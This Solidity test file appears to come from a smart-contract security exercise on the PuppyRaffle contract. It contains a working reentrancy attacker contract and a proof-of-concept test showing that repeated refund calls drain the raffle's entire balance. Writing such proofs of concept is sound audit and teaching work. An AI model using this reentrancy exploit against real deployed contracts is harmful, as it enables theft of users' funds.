// SPDX-License-Identifier: MIT
pragma solidity ^0.7.6;
pragma abicoder v2;

import {Test, console} from "forge-std/Test.sol";
import {PuppyRaffle} from "../src/PuppyRaffle.sol";

contract ReentrancyAttacker {
    PuppyRaffle raffle;
    uint256 entranceFee;
    uint256 attackerIndex;

    constructor(PuppyRaffle _raffle) {
        raffle = _raffle;
        entranceFee = _raffle.entranceFee();
    }

    function attack() external payable {
        address[] memory players = new address[](1);
        players[0] = address(this);
        raffle.enterRaffle{value: entranceFee}(players);
        attackerIndex = raffle.getActivePlayerIndex(address(this));
        raffle.refund(attackerIndex);
    }

    receive() external payable {
        if (address(raffle).balance >= entranceFee) {
            raffle.refund(attackerIndex);
        }
    }
}

contract ReentrancyPoC is Test {
    PuppyRaffle raffle;
    uint256 entranceFee = 1 ether;

    function setUp() public {
        raffle = new PuppyRaffle(entranceFee, address(99), 1 days);
        address[] memory players = new address[](4);
        players[0] = address(1);
        players[1] = address(2);
        players[2] = address(3);
        players[3] = address(4);
        raffle.enterRaffle{value: entranceFee * 4}(players);
    }

    function test_refundReentrancy() public {
        ReentrancyAttacker attacker = new ReentrancyAttacker(raffle);
        console.log("Raffle before:", address(raffle).balance);
        attacker.attack{value: entranceFee}();
        console.log("Raffle after: ", address(raffle).balance);
        console.log("Attacker has: ", address(attacker).balance);
        assertEq(address(raffle).balance, 0);
        assertEq(address(attacker).balance, 5 ether);
    }
}
